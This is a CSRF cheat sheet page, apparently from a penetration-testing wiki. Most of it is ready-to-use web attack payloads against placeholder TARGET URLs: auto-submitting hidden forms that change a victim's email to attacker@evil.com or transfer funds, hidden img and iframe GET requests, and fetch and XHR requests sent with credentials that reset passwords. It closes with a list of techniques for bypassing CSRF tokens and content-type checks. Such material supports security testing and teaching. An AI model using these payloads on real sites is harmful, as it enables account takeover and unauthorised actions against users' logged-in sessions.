---
title: "CSRF Cheat Sheet: Request Payloads and Token Validation"
description: >-
  Cross-site request forgery examples using auto-submit forms, XHR and Fetch, with token validation, cookie behavior and content-type checks.
icon: arrows-rotate
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# CSRF

## CSRF — Cheat Sheet

{% hint style="info" %}
**What is CSRF?**

Cross-Site Request Forgery makes a browser send a state-changing request using an existing login session. A successful request requires both an accepted request format and credentials that the browser actually sends; reading the response is a separate CORS question.
{% endhint %}

<details open>

<summary>Auto-Submit Forms</summary>

{% code title="Auto-submit hidden form" overflow="wrap" %}
```html
<form action="https://TARGET/change-email" method="POST"><input type="hidden" name="email" value="attacker@evil.com"/></form><script>document.forms[0].submit();</script>
```
{% endcode %}

{% code title="JSON body via form enctype trick" overflow="wrap" %}
```html
<form action="https://TARGET/transfer" method="POST" enctype="text/plain"><input name='{"amount":1000,"to":"attacker","ignore":"'value='"}'/></form><script>document.forms[0].submit();</script>
```
{% endcode %}

{% code title="GET-based CSRF via image tag" overflow="wrap" %}
```html
<img src="https://TARGET/delete?id=1" style="display:none">
```
{% endcode %}

{% code title="GET-based CSRF via iframe" overflow="wrap" %}
```html
<iframe src="https://TARGET/action?param=value" style="display:none"></iframe>
```
{% endcode %}

</details>

<details open>

<summary>XHR / Fetch CSRF</summary>

{% code title="Fetch API CSRF with credentials" overflow="wrap" %}
```html
<script>fetch("https://TARGET/api/change-password",{method:"POST",credentials:"include",headers:{"Content-Type":"application/x-www-form-urlencoded"},body:"password=hacked"})</script>
```
{% endcode %}

{% code title="XHR CSRF with credentials" overflow="wrap" %}
```html
<script>var x=new XMLHttpRequest();x.open("POST","https://TARGET/api/action");x.withCredentials=true;x.setRequestHeader("Content-Type","application/x-www-form-urlencoded");x.send("param=value");</script>
```
{% endcode %}

{% code title="JSON CSRF via fetch (needs permissive CORS)" overflow="wrap" %}
```html
<script>fetch("https://TARGET/api/action",{method:"POST",credentials:"include",headers:{"Content-Type":"application/json"},body:JSON.stringify({key:"value"})})</script>
```
{% endcode %}

</details>

<details open>

<summary>Token Bypass</summary>

{% code title="Test if token is actually validated" overflow="wrap" %}
```text
Remove CSRF token parameter entirely
```
{% endcode %}

{% code title="Test for empty token acceptance" overflow="wrap" %}
```text
Use empty string as CSRF token value
```
{% endcode %}

{% code title="Test if token is tied to session" overflow="wrap" %}
```text
Swap CSRF token from another session
```
{% endcode %}

{% code title="Method override bypass" overflow="wrap" %}
```text
Change POST to GET and move params to query string
```
{% endcode %}

{% code title="Content-Type bypass (avoids preflight)" overflow="wrap" %}
```text
Change Content-Type to text/plain or multipart/form-data
```
{% endcode %}

{% code title="Test for token reuse / non-rotation" overflow="wrap" %}
```text
Use same CSRF token value twice
```
{% endcode %}

</details>
